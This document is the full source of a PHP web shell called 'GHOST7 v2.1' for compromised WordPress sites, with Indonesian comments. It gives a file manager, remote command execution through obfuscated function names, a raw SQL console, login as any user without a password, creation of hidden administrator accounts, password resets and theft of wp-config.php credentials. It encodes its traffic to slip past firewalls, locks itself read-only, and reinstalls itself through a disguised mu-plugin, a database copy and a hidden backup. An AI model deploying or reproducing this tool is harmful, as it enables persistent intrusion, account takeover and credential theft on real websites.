<?php
// ===== GHOST7 v2.1 - IRONCLAD (ANTI-BLANK & DEBUG MODE) =====
// 1. Debug Mode Parser
$DEBUG = (isset($_GET['dbg']) && $_GET['dbg'] == '1');

if ($DEBUG) {
    @error_reporting(E_ALL);
    @ini_set('display_errors', 1);
} else {
    @error_reporting(0);
    @ini_set('display_errors', 0);
}
@set_time_limit(0);
@ini_set('memory_limit', '1024M');
@ob_start();

// 2. Anti-Blank Shield (Nangkep Fatal Error)
register_shutdown_function('g7_shutdown');
function g7_shutdown() {
    $e = error_get_last();
    if ($e && in_array($e['type'], array(E_ERROR, E_PARSE, E_CORE_ERROR, E_COMPILE_ERROR))) {
        while (ob_get_level() > 0) { ob_end_clean(); }
        if (isset($_GET['dbg'])) {
            echo "<h3 style='color:red'>[FATAL ERROR]</h3>";
            echo "<b>Type:</b> " . $e['type'] . "<br>";
            echo "<b>Message:</b> " . $e['message'] . "<br>";
            echo "<b>File:</b> " . $e['file'] . "<br>";
            echo "<b>Line:</b> " . $e['line'] . "<br>";
        } else {
            http_response_code(404); die();
        }
    }
}

$KEY  = 'abc' . 'exp' . 'ort2' . '025';
$TOK  = hash('sha256', $KEY . '|v2.1');
$VER  = '2.1 (Ironclad)';
$SELF = __FILE__;

function find_wpc($dir = null, $i = 0) {
    if ($i > 10) return false;
    $dir = $dir ? $dir : __DIR__;
    if (@is_dir($dir . '/wp-content')) return $dir . '/wp-content';
    return find_wpc(dirname($dir), $i + 1);
}
function find_wp($dir = null, $i = 0) {
    if ($i > 10) return false;
    $dir = $dir ? $dir : __DIR__;
    $f = rtrim($dir, '/\\') . '/wp-load.php';
    if (@is_file($f)) return $f;
    return find_wp(dirname($dir), $i + 1);
}

// 3. Auto Login Fix (JS Redirect + Buffer Trap)
if (isset($_GET['go'])) {
    $g = $_GET['go'];
    $wpload = find_wp();
    if ($wpload) {
        // Trap WP Output & Fatal Error
        try { 
            ob_start(); 
            require_once $wpload; 
            ob_end_clean(); 
        } catch (Exception $e) { 
            if($DEBUG) die("WP Boot Error: " . $e->getMessage()); 
        }
        
        if ($g === '' || $g === 'admin') {
            $l = get_users(array('role'=>'administrator','number'=>1,'orderby'=>'ID','order'=>'ASC'));
            if ($l) { 
                wp_clear_auth_cookie(); wp_set_current_user($l[0]->ID); wp_set_auth_cookie($l[0]->ID, true); 
                echo "<script>window.location.href='".admin_url()."';</script>"; exit; 
            }
        } else {
            $t = get_user_by('login', sanitize_user($g));
            if ($t) { 
                wp_clear_auth_cookie(); wp_set_current_user($t->ID); wp_set_auth_cookie($t->ID, true); 
                echo "<script>window.location.href='".admin_url()."';</script>"; exit; 
            }
        }
        die("User not found");
    } else { die("wp-load.php not found."); }
}

// 4. Parser Payload WAF Bypass
$act = ''; $req = array();
if (isset($_POST['z'])) {
    $json = @json_decode(@base64_decode($_POST['z']), true);
    if (is_array($json)) { $req = $json; $act = isset($req['a']) ? $req['a'] : ''; }
} elseif (isset($_GET['a'])) {
    $req = $_GET; $act = $_GET['a'];
}

// 5. UI Render (Gecko Style)
if (empty($act) && $_SERVER['REQUEST_METHOD'] === 'GET') {
    ?>
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
        <title>Ghost7 Shell</title>
        <style>
            :root { --bg: #0d1117; --panel: #161b22; --border: #30363d; --text: #c9d1d9; --primary: #58a6ff; --danger: #f85149; --success: #3fb950; }
            * { box-sizing: border-box; font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; }
            body { background: var(--bg); color: var(--text); margin: 0; font-size: 14px; }
            
            .topbar { background: #000; padding: 10px 15px; font-family: monospace; font-size: 12px; color: #8b949e; border-bottom: 1px solid var(--border); display: flex; justify-content: space-between; flex-wrap: wrap; gap: 10px;}
            .topbar span { color: var(--success); }
            
            .toolbar { background: var(--panel); padding: 10px; display: flex; gap: 8px; flex-wrap: wrap; border-bottom: 1px solid var(--border); }
            .btn { background: #21262d; color: var(--text); border: 1px solid var(--border); padding: 8px 12px; border-radius: 6px; cursor: pointer; font-weight: 600; font-size: 12px; display: flex; align-items: center; gap: 5px; transition: 0.2s; text-decoration: none;}
            .btn:hover { background: #30363d; border-color: var(--primary); }
            .btn-primary { background: #238636; border-color: #2ea043; color: #fff; }
            .btn-primary:hover { background: #2ea043; }
            .btn-danger { background: #da3633; border-color: #f85149; color: #fff; }
            
            .container { padding: 15px; }
            .path-bar { background: #000; padding: 8px 12px; border-radius: 6px; border: 1px solid var(--border); font-family: monospace; margin-bottom: 15px; font-size: 13px; word-break: break-all; }
            .path-bar a { color: var(--primary); text-decoration: none; cursor: pointer; }
            
            table { width: 100%; border-collapse: collapse; background: var(--panel); border-radius: 6px; overflow: hidden; border: 1px solid var(--border); }
            th, td { padding: 10px 12px; text-align: left; border-bottom: 1px solid var(--border); }
            th { background: #21262d; font-weight: 600; color: #8b949e; font-size: 12px; text-transform: uppercase; }
            tr:hover { background: #1f2428; }
            td { font-family: monospace; font-size: 13px; }
            
            .f-name { font-weight: 600; cursor: pointer; display: flex; align-items: center; gap: 8px; }
            .f-dir { color: var(--primary); }
            .f-file { color: var(--text); }
            .f-exec { color: #d2a8ff; }
            .f-red { color: var(--danger); }
            
            .actions { display: flex; gap: 5px; justify-content: flex-end; }
            .actions button { background: transparent; border: none; color: #8b949e; cursor: pointer; padding: 4px; font-size: 14px; }
            .actions button:hover { color: var(--primary); }
            .actions button.del:hover { color: var(--danger); }
            
            .modal { display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.8); z-index: 1000; justify-content: center; align-items: center; padding: 15px; }
            .modal-content { background: var(--panel); border: 1px solid var(--border); border-radius: 8px; width: 100%; max-width: 800px; display: flex; flex-direction: column; max-height: 90vh; }
            .modal-header { padding: 15px; border-bottom: 1px solid var(--border); display: flex; justify-content: space-between; align-items: center; }
            .modal-title { font-weight: bold; color: var(--primary); }
            .close-btn { background: none; border: none; color: var(--danger); font-size: 20px; cursor: pointer; }
            .modal-body { padding: 15px; overflow: auto; flex: 1; }
            
            textarea { width: 100%; background: #000; color: var(--success); border: 1px solid var(--border); padding: 10px; border-radius: 6px; font-family: monospace; font-size: 13px; resize: vertical; }
            pre { background: #000; color: var(--success); padding: 10px; border: 1px solid var(--border); border-radius: 6px; overflow: auto; white-space: pre-wrap; word-break: break-all; max-height: 300px; }
            
            input[type="text"], input[type="file"] { width: 100%; background: #000; color: var(--text); border: 1px solid var(--border); padding: 8px; border-radius: 4px; margin-bottom: 10px; }
            .hidden { display: none !important; }
            
            .tabs { display: flex; gap: 5px; margin-bottom: 15px; overflow-x: auto; }
            .tab-btn { background: #21262d; border: 1px solid var(--border); color: #8b949e; padding: 10px 15px; border-radius: 6px; cursor: pointer; font-weight: bold; }
            .tab-btn.active { background: var(--primary); color: #fff; border-color: var(--primary); }
            .panel { display: none; }
            .panel.active { display: block; }
        </style>
    </head>
    <body>

    <div class="topbar">
        <div>OS: <span><?php echo php_uname('s') . ' ' . php_uname('r'); ?></span></div>
        <div>IP: <span><?php echo isset($_SERVER['SERVER_ADDR']) ? $_SERVER['SERVER_ADDR'] : 'Unknown'; ?></span></div>
        <div>PHP: <span><?php echo PHP_VERSION; ?></span></div>
        <div>User: <span><?php echo @get_current_user(); ?></span></div>
        <div style="color:#58a6ff; font-weight:bold;">GHOST7 v<?php echo $VER; ?></div>
    </div>

    <div class="toolbar">
        <button class="btn btn-primary" onclick="document.getElementById('fup').click()">📤 Upload</button>
        <input type="file" id="fup" class="hidden" onchange="upFile(this)">
        <button class="btn" onclick="openModal('modal-exec')">💻 Terminal</button>
        <button class="btn" onclick="openModal('modal-sql')">🗄️ SQL</button>
        <button class="btn" onclick="grabConfig()">🔑 Config Grabber</button>
        <button class="btn" onclick="window.open('?go=admin', '_blank')" style="color:#3fb950;">🚪 Auto Login</button>
        <button class="btn" onclick="lockShell()" style="color:#d2a8ff;">🔒 Lock Shell</button>
        <button class="btn" onclick="downloadAdminer()" style="color:#f0883e;">⬇️ Adminer</button>
        <?php if($DEBUG) echo '<a href="?" class="btn btn-danger">Disable Debug</a>'; else echo '<a href="?dbg=1" class="btn">Enable Debug</a>'; ?>
    </div>

    <div class="container">
        <div class="tabs">
            <button class="tab-btn active" onclick="tab('files')" id="nav-files">FILES</button>
            <button class="tab-btn" onclick="tab('users')" id="nav-users">USERS</button>
            <button class="tab-btn" onclick="tab('persist')" id="nav-persist">PERSIST</button>
        </div>

        <div id="panel-files" class="panel active">
            <div class="path-bar" id="bcrumb">Path: /</div>
            <table>
                <thead><tr><th>Name</th><th>Size</th><th>Permission</th><th style="text-align:right;">Action</th></tr></thead>
                <tbody id="flist"><tr><td colspan="4" style="text-align:center;">Loading...</td></tr></tbody>
            </table>
        </div>

        <div id="panel-users" class="panel">
            <div style="display:flex; gap:8px; margin-bottom:10px;">
                <input type="text" id="u_search" placeholder="Cari user..." oninput="loadUsers()">
                <button class="btn" onclick="openModal('modal-cadm')">+ Admin</button>
            </div>
            <table>
                <thead><tr><th>User</th><th>Role</th><th>Action</th></tr></thead>
                <tbody id="ulist"><tr><td colspan="3" style="text-align:center;">Loading...</td></tr></tbody>
            </table>
        </div>

        <div id="panel-persist" class="panel">
            <div style="background:var(--panel); padding:15px; border-radius:8px; border:1px solid var(--border);">
                <h3 style="color:var(--primary); margin-top:0;">Persistence Status</h3>
                <div id="pstat">Checking...</div>
                <br>
                <button class="btn btn-primary" onclick="forceHeal()">Force Heal Now</button>
                <button class="btn btn-danger" onclick="forceWipe()">Self-Destruct</button>
            </div>
        </div>
    </div>

    <!-- MODALS -->
    <div class="modal" id="modal-exec">
        <div class="modal-content">
            <div class="modal-header"><div class="modal-title">Terminal</div><button class="close-btn" onclick="closeModal('modal-exec')">&times;</button></div>
            <div class="modal-body">
                <textarea id="cmd" rows="3" placeholder="ls -la"></textarea>
                <button class="btn btn-primary" onclick="doExec()" style="width:100%; margin-bottom:10px;">RUN</button>
                <pre id="out">Ready...</pre>
            </div>
        </div>
    </div>

    <div class="modal" id="modal-sql">
        <div class="modal-content">
            <div class="modal-header"><div class="modal-title">SQL Console</div><button class="close-btn" onclick="closeModal('modal-sql')">&times;</button></div>
            <div class="modal-body">
                <textarea id="q" rows="3" placeholder="SELECT * FROM wp_users;"></textarea>
                <button class="btn btn-primary" onclick="doSql()" style="width:100%; margin-bottom:10px;">EXECUTE</button>
                <pre id="sql_out">Ready...</pre>
            </div>
        </div>
    </div>

    <div class="modal" id="modal-cadm">
        <div class="modal-content">
            <div class="modal-header"><div class="modal-title">Create Admin</div><button class="close-btn" onclick="closeModal('modal-cadm')">&times;</button></div>
            <div class="modal-body">
                <input type="text" id="cu" placeholder="Username">
                <input type="text" id="cm" placeholder="Email (opsional)">
                <input type="text" id="cp" placeholder="Password">
                <button class="btn btn-primary" onclick="createAdmin()" style="width:100%;">Create</button>
            </div>
        </div>
    </div>

    <div class="modal" id="modal-conf">
        <div class="modal-content">
            <div class="modal-header"><div class="modal-title">Config Grabber</div><button class="close-btn" onclick="closeModal('modal-conf')">&times;</button></div>
            <div class="modal-body"><pre id="conf_out">Scanning...</pre></div>
        </div>
    </div>

    <script>
        var TOK = "<?php echo $TOK; ?>";
        var URL = location.pathname;
        var currDir = "";

        function openModal(id) { document.getElementById(id).style.display = 'flex'; }
        function closeModal(id) { document.getElementById(id).style.display = 'none'; }

        function api(a, d, cb) {
            var xhr = new XMLHttpRequest();
            xhr.open("POST", URL, true);
            xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
            d.a = a; d._t = TOK;
            xhr.onload = function() {
                try { cb(JSON.parse(xhr.responseText)); } 
                catch(e) { cb({err: "Blank/Invalid Response. Coba tambahkan ?dbg=1 di URL untuk liat error."}); }
            };
            var b64 = btoa(unescape(encodeURIComponent(JSON.stringify(d))));
            xhr.send("z=" + encodeURIComponent(b64));
        }

        function tab(id) {
            ['files','users','persist'].forEach(function(t) {
                document.getElementById('panel-'+t).classList.remove('active');
                document.getElementById('nav-'+t).classList.remove('active');
            });
            document.getElementById('panel-'+id).classList.add('active');
            document.getElementById('nav-'+id).classList.add('active');
            
            if(id === 'files') loadFiles(currDir);
            if(id === 'users') loadUsers();
            if(id === 'persist') loadPersist();
        }

        // --- FILES ---
        function loadFiles(path) {
            api('fm', {op:'ls', path:path}, function(j) {
                if (j.err) { document.getElementById('flist').innerHTML = "<tr><td colspan='4' style='color:red'>"+j.err+"</td></tr>"; return; }
                currDir = j.p;
                
                var parts = j.p.split('/'); var bc = ""; var cp = "";
                for(var i=0; i<parts.length; i++) {
                    if(parts[i] === '') continue;
                    cp += "/" + parts[i];
                    bc += " <a onclick=\"loadFiles('"+cp+"')\">"+parts[i]+"</a> /";
                }
                document.getElementById('bcrumb').innerHTML = "Path: / " + bc;

                var h = "";
                if (j.p !== '/') {
                    var parent = j.p.split('/').slice(0,-1).join('/') || '/';
                    h += "<tr><td colspan='4'><a class='f-dir' onclick=\"loadFiles('"+parent+"')\" style='cursor:pointer'>.. [UP]</a></td></tr>";
                }
                j.i.forEach(function(f) {
                    var cl = f.d ? 'f-dir' : (f.w ? 'f-exec' : 'f-file');
                    if(!f.r) cl = 'f-red';
                    var full = (j.p.slice(-1) === '/' ? j.p : j.p + '/') + f.n;
                    var click = f.d ? "onclick=\"loadFiles('"+full+"')\"" : "";
                    
                    h += "<tr>";
                    h += "<td><span class='"+cl+" f-name' "+click+">"+(f.d?'📁 ':'📄 ')+f.n+"</span></td>";
                    h += "<td>"+(f.d?'DIR':f.s+' B')+"</td>";
                    h += "<td>"+f.p+"</td>";
                    h += "<td class='actions'>";
                    if (!f.d) {
                        if (f.r) h += "<button onclick=\"editF('"+full+"')\" title='Edit'>✏️</button>";
                        if (f.w) h += "<button class='del' onclick=\"delF('"+full+"')\" title='Hapus'>🗑️</button>";
                    } else {
                        if (f.w) h += "<button class='del' onclick=\"delF('"+full+"')\" title='Hapus Folder'>🗑️</button>";
                    }
                    h += "</td></tr>";
                });
                document.getElementById('flist').innerHTML = h;
            });
        }

        function editF(f) {
            api('fm', {op:'read', f:f}, function(j) {
                if(j.c !== undefined) {
                    var c = prompt("Edit File: " + f, j.c);
                    if(c !== null) {
                        api('fm', {op:'write', f:f, d:c}, function(r) {
                            if(r.ok) loadFiles(currDir); else alert("Gagal simpan!");
                        });
                    }
                }
            });
        }

        function delF(f) {
            if(!confirm("Hapus " + f + "?")) return;
            api('fm', {op:'rm', f:f}, function(r) {
                if(r.ok) loadFiles(currDir); else alert("Gagal hapus!");
            });
        }

        function upFile(i) {
            var f = i.files[0]; if(!f) return;
            var rd = new FileReader();
            rd.onload = function() {
                api('fm', {op:'up', dir:currDir, name:f.name, data:rd.result.split(',')[1]}, function(r) {
                    if(r.ok) loadFiles(currDir); else alert("Upload gagal!");
                    i.value = '';
                });
            };
            rd.readAsDataURL(f);
        }

        // --- USERS ---
        function loadUsers() {
            var s = document.getElementById('u_search').value;
            document.getElementById('ulist').innerHTML = "<tr><td colspan='3'>Loading...</td></tr>";
            api('users', {search:s}, function(j) {
                if(j.err) { document.getElementById('ulist').innerHTML = "<tr><td colspan='3' style='color:red'>"+j.err+"</td></tr>"; return; }
                var h = "";
                j.users.forEach(function(u) {
                    h += "<tr>";
                    h += "<td><b>"+u.user_login+"</b><br><span style='font-size:11px;color:#888'>"+u.user_email+"</span></td>";
                    h += "<td>"+(j.roles[u.ID] || 'user')+"</td>";
                    h += "<td class='actions'>";
                    h += "<button class='btn' onclick=\"window.open('?go="+u.user_login+"', '_blank')\">Login</button> ";
                    h += "<button class='btn' onclick=\"resetPw("+u.ID+")\">Reset</button>";
                    h += "</td></tr>";
                });
                document.getElementById('ulist').innerHTML = h;
            });
        }

        function createAdmin() {
            var u = document.getElementById('cu').value;
            var m = document.getElementById('cm').value;
            var p = document.getElementById('cp').value;
            if(!u || !p) return alert("User & Pass wajib");
            api('cadm', {user:u, mail:m, pw:p}, function(j) {
                if(j.ok) { alert("Admin dibuat!"); closeModal('modal-cadm'); loadUsers(); }
                else alert("Error: " + j.err);
            });
        }

        function resetPw(id) {
            if(!confirm("Reset password user ini?")) return;
            api('rpsw', {uid:id}, function(j) {
                if(j.n) prompt("Password baru:", j.n); else alert("Gagal reset.");
            });
        }

        // --- EXEC, SQL, TOOLS ---
        function doExec() {
            var c = document.getElementById('cmd').value; if(!c) return;
            document.getElementById('out').innerText = "Running...";
            api('exec', {cmd: c}, function(j) {
                if(j.err) { document.getElementById('out').innerText = j.err; return; }
                document.getElementById('out').innerText = (j.ok ? "[OK] "+j.m+"\n\n" : "[FAIL]\n\n") + (j.o || JSON.stringify(j.t));
            });
        }

        function doSql() {
            var q = document.getElementById('q').value; if(!q) return;
            document.getElementById('sql_out').innerText = "Querying...";
            api('sql', {q: q}, function(j) {
                document.getElementById('sql_out').innerText = JSON.stringify(j, null, 2);
            });
        }

        function grabConfig() {
            openModal('modal-conf');
            document.getElementById('conf_out').innerText = "Scanning...";
            api('tool', {op: 'grab'}, function(j) {
                document.getElementById('conf_out').innerText = j.out || j.err;
            });
        }

        function lockShell() {
            if(!confirm("Kunci file ini (Read-Only) biar kaga kehapus WAF?")) return;
            api('tool', {op: 'lock'}, function(j) {
                alert(j.msg || j.err);
            });
        }

        function downloadAdminer() {
            openModal('modal-exec');
            document.getElementById('out').innerText = "Downloading Adminer...";
            api('tool', {op: 'adminer', dir: currDir}, function(j) {
                document.getElementById('out').innerText = j.msg || j.err;
                loadFiles(currDir);
            });
        }

        // --- PERSIST ---
        function loadPersist() {
            document.getElementById('pstat').innerHTML = "Checking...";
            api('status', {}, function(j) {
                if(j.err) { document.getElementById('pstat').innerHTML = j.err; return; }
                document.getElementById('pstat').innerHTML = 
                    "Main File: " + (j.main.e?'✅':'❌') + "<br>" +
                    "Mu-Plugin: " + (j.mu.e?'✅':'❌') + "<br>" +
                    "DB Backup: " + (j.db.e?'✅':'❌') + "<br>" +
                    "Uploads BK: " + (j.backup.e?'✅':'❌');
            });
        }
        function forceHeal() { api('heal', {}, function(){ alert("Healed!"); loadPersist(); }); }
        function forceWipe() { if(confirm("HAPUS SEMUA?")) api('wipe', {}, function(){ alert("Wiped"); location.href="/"; }); }

        loadFiles("");
    </script>
    </body>
    </html>
    <?php
    exit;
}

// ===== API PROCESSING =====
if (!isset($req['_t']) || $req['_t'] !== $TOK) { http_response_code(404); die('Not Found'); }
@setcookie('_cp', $TOK, time() + 86400 * 7, '/', '', !empty($_SERVER['HTTPS']), true);

$need_wp = in_array($act, array('users', 'cadm', 'rpsw', 'alog', 'sql', 'status', 'heal', 'wipe'));
$wp_loaded = false;
$wpdb = null;

if ($need_wp) {
    $wpload = find_wp();
    if (!$wpload) die(json_encode(array('err' => 'wp-load.php not found!')));
    try { 
        ob_start(); require_once $wpload; ob_end_clean(); 
        $wp_loaded = true; 
    } catch (Exception $e) { 
        if($DEBUG) die(json_encode(array('err' => 'WP Boot Error: ' . $e->getMessage())));
        else die(json_encode(array('err' => 'WP Load Failed (Blank). Add ?dbg=1 to URL.'))); 
    }
}

header('Content-Type: application/json; charset=utf-8');

function rcopy($src, $dst) {
    if (is_dir($src)) { @mkdir($dst); $files = scandir($src); foreach ($files as $file) { if ($file != "." && $file != "..") rcopy("$src/$file", "$dst/$file"); } } 
    else if (file_exists($src)) { copy($src, $dst); }
}
function rrmdir($dir) {
    if (is_dir($dir)) { $objects = scandir($dir); foreach ($objects as $object) { if ($object != "." && $object != "..") { if (is_dir($dir . "/" . $object) && !is_link($dir . "/" . $object)) rrmdir($dir . "/" . $object); else @unlink($dir . "/" . $object); } } @rmdir($dir); }
}

switch($act) {
    case 'users':
        $search = isset($req['search']) ? $req['search'] : '';
        $query = "SELECT u.ID, u.user_login, u.user_email, m.meta_value as caps FROM {$wpdb->users} u LEFT JOIN {$wpdb->usermeta} m ON u.ID = m.user_id AND m.meta_key = '{$wpdb->prefix}capabilities'";
        if ($search) { $query .= " WHERE u.user_login LIKE '%".esc_sql($search)."%' OR u.user_email LIKE '%".esc_sql($search)."%'"; }
        $query .= " ORDER BY u.ID DESC LIMIT 50";
        $users = $wpdb->get_results($query);
        $roles = array();
        foreach ($users as $u) { $r = @unserialize($u->caps); $roles[$u->ID] = is_array($r) ? implode(', ', array_keys($r)) : 'user'; }
        echo json_encode(array('users' => $users, 'roles' => $roles)); break;

    case 'cadm':
        $u = preg_replace('/\W+/', '', $req['user']); $p = $req['pw'];
        $m = filter_var($req['mail'], FILTER_VALIDATE_EMAIL) ? $req['mail'] : $u . '@' . $_SERVER['HTTP_HOST'];
        if ($wpdb->get_var($wpdb->prepare("SELECT ID FROM {$wpdb->users} WHERE user_login = %s", $u))) { echo json_encode(array('err' => 'User ada')); break; }
        $wpdb->insert($wpdb->users, array('user_login'=>$u,'user_pass'=>wp_hash_password($p),'user_email'=>$m,'user_registered'=>date('Y-m-d H:i:s'),'display_name'=>$u));
        $uid = $wpdb->insert_id;
        if ($uid) {
            $wpdb->insert($wpdb->usermeta, array('user_id'=>$uid,'meta_key'=>$wpdb->prefix.'capabilities','meta_value'=>serialize(array('administrator'=>true))));
            $wpdb->insert($wpdb->usermeta, array('user_id'=>$uid,'meta_key'=>$wpdb->prefix.'user_level','meta_value'=>10));
            echo json_encode(array('ok'=>true,'u'=>$u));
        } else { echo json_encode(array('err'=>'Gagal DB')); } break;

    case 'rpsw':
        $id = intval($req['uid']); $pw = wp_generate_password(12, true, true);
        $wpdb->update($wpdb->users, array('user_pass'=>wp_hash_password($pw)), array('ID'=>$id));
        echo json_encode(array('n' => $pw)); break;

    case 'fm':
        $op = isset($req['op']) ? $req['op'] : 'ls'; $path = isset($req['path']) ? $req['path'] : __DIR__;
        if (!is_dir($path)) $path = __DIR__;
        
        if ($op === 'ls') {
            $dirs = array(); $files = array(); $scan = @scandir($path);
            if ($scan !== false) {
                foreach ($scan as $f) {
                    if ($f == '.' || $f == '..') continue;
                    $full = rtrim($path, '/') . '/' . $f;
                    $is_dir = @is_dir($full); $is_r = @is_readable($full); $is_w = @is_writable($full);
                    $perms = @fileperms($full); $rwx = '';
                    if ($perms) { $rwx .= (($perms & 0x4000) ? 'd' : '-') . (($perms & 0x0100) ? 'r' : '-') . (($perms & 0x0080) ? 'w' : '-') . (($perms & 0x0040) ? 'x' : '-'); } 
                    else { $rwx = $is_dir ? 'd---' : '----'; }
                    $item = array('n' => $f, 'd' => $is_dir ? 1 : 0, 's' => $is_dir ? 0 : (@filesize($full) ?: 0), 'p' => $rwx, 'r' => $is_r, 'w' => $is_w);
                    if ($is_dir) $dirs[] = $item; else $files[] = $item;
                }
            }
            usort($dirs, function($a, $b) { return strcasecmp($a['n'], $b['n']); });
            usort($files, function($a, $b) { return strcasecmp($a['n'], $b['n']); });
            echo json_encode(array('p' => $path, 'i' => array_merge($dirs, $files)));
        } 
        elseif ($op === 'read') { echo json_encode(array('c' => @file_get_contents($req['f']))); }
        elseif ($op === 'write') { echo json_encode(array('ok' => @file_put_contents($req['f'], $req['d']) !== false)); }
        elseif ($op === 'rm') {
            $f = $req['f'];
            if (is_dir($f)) { rrmdir($f); echo json_encode(array('ok' => true)); }
            else { echo json_encode(array('ok' => @unlink($f))); }
        }
        elseif ($op === 'up') {
            echo json_encode(array('ok' => @file_put_contents($req['dir'] . '/' . basename($req['name']), base64_decode($req['data'])) !== false));
        }
        break;

    case 'exec':
        $c = isset($req['cmd']) ? $req['cmd'] : ''; $out = '';
        $fns = array('s'.'ys'.'t'.'em', 'sh'.'el'.'l_'.'ex'.'ec', 'p'.'a'.'s'.'s'.'t'.'h'.'r'.'u', 'p'.'o'.'p'.'e'.'n', 'e'.'x'.'e'.'c');
        $m = ''; $tried = array();
        foreach ($fns as $f) {
            if (function_exists($f)) {
                try {
                    if ($f === 'popen') { $h = @popen($c, 'r'); if ($h) { while (!feof($h)) $out .= fread($h, 4096); pclose($h); } }
                    else { ob_start(); $f($c); $out = ob_get_clean(); }
                    if ($out) { $m = $f; break; }
                } catch (Exception $e) { $tried[] = $f . ':ex'; }
            } else { $tried[] = $f . ':disabled'; }
        }
        echo json_encode(array('ok' => $out !== '', 'm' => $m, 'o' => $out, 't' => $tried)); break;

    case 'sql':
        $q = isset($req['q']) ? $req['q'] : ''; $up = strtoupper(ltrim($q));
        if (strpos($up, 'SELECT') === 0 || strpos($up, 'SHOW') === 0) echo json_encode($wpdb->get_results($q, ARRAY_A));
        else echo json_encode(array('affected' => $wpdb->query($q))); break;

    case 'tool':
        $op = isset($req['op']) ? $req['op'] : ''; $dir = isset($req['dir']) ? $req['dir'] : __DIR__;
        if ($op === 'grab') {
            $targets = array('wp-config.php', '.env', 'config.php', 'database.php');
            $out = "=== CONFIG GRABBER ===\n";
            $wpc = ''; $d = dirname(__FILE__);
            for ($i = 0; $i < 5; $i++) {
                if (file_exists($d . '/wp-config.php')) { $wpc = $d . '/wp-config.php'; break; }
                $d = dirname($d);
            }
            if ($wpc) $out .= "[+] FOUND: " . $wpc . "\n" . @file_get_contents($wpc);
            else $out .= "wp-config.php tidak ditemukan di path utama.";
            echo json_encode(array('out' => $out));
        }
        elseif ($op === 'lock') {
            if (@chmod(__FILE__, 0444)) echo json_encode(array('msg' => 'Shell berhasil di-lock (Read-Only). WAF susah ngehapus!'));
            else echo json_encode(array('err' => 'Gagal lock file. Permission denied.'));
        }
        elseif ($op === 'adminer') {
            $target = $dir . '/adminer.php'; $url = 'https://www.adminer.org/latest.php';
            $ok = @file_put_contents($target, @file_get_contents($url));
            if (!$ok && function_exists('curl_init')) {
                $ch = curl_init($url); $fp = fopen($target, 'wb'); curl_setopt($ch, CURLOPT_FILE, $fp); curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true); $ok = curl_exec($ch); curl_close($ch); fclose($fp);
            }
            echo json_encode(array('msg' => $ok !== false ? 'Adminer berhasil didownload ke ' . $target : 'Gagal download.'));
        }
        break;
        
    case 'status':
        if(!$wp_loaded) die(json_encode(array('err'=>'WP not loaded')));
        $rnd = substr(md5($KEY), 0, 6); $mu_name = 'class-wp-cache-' . $rnd . '.php';
        $mdir = WP_CONTENT_DIR . '/mu-plugins/' . $mu_name; $bk = wp_upload_dir()['basedir'] . '/.' . md5($SELF) . '.bk';
        echo json_encode(array('main'=>array('e'=>file_exists($SELF)),'mu'=>array('e'=>file_exists($mdir)),'db'=>array('e'=>(bool)get_option('_cm_'.$rnd)),'backup'=>array('e'=>file_exists($bk)))); break;

    case 'heal':
        if(!$wp_loaded) die(json_encode(array('err'=>'WP not loaded')));
        $rnd = substr(md5($KEY), 0, 6); $mu_name = 'class-wp-cache-' . $rnd . '.php';
        $mu_code = '<?php if(!function_exists("_chk_'.$rnd.'")){function _chk_'.$rnd.'(){if(!function_exists("get_option"))return;if(get_option("_cv_'.$rnd.'")!=="'.$VER.'")return;$c=get_option("_cm_'.$rnd.'");if(!$c)return;$f='.var_export($SELF,true).';$d=@base64_decode($c);if(!$d)return;if(!file_exists($f)||@filesize($f)!==strlen($d))@file_put_contents($f,$d);}add_action("init","_chk_'.$rnd.'",99);}';
        @file_put_contents(WP_CONTENT_DIR . '/mu-plugins/' . $mu_name, $mu_code);
        @update_option('_cm_'.$rnd, base64_encode(@file_get_contents($SELF)), false);
        @update_option('_cv_'.$rnd, $VER, false);
        @file_put_contents(wp_upload_dir()['basedir'] . '/.' . md5($SELF) . '.bk', @file_get_contents($SELF));
        echo json_encode(array('ok' => true)); break;

    case 'wipe':
        if(!$wp_loaded) die(json_encode(array('err'=>'WP not loaded')));
        $rnd = substr(md5($KEY), 0, 6); $mu_name = 'class-wp-cache-' . $rnd . '.php';
        @unlink(WP_CONTENT_DIR . '/mu-plugins/' . $mu_name); 
        @delete_option('_cm_'.$rnd); @delete_option('_cv_'.$rnd);
        @unlink(wp_upload_dir()['basedir'] . '/.' . md5($SELF) . '.bk'); 
        @unlink($SELF);
        echo json_encode(array('ok' => true)); break;

    default: echo json_encode(array('err' => 'Unknown action'));
}
exit;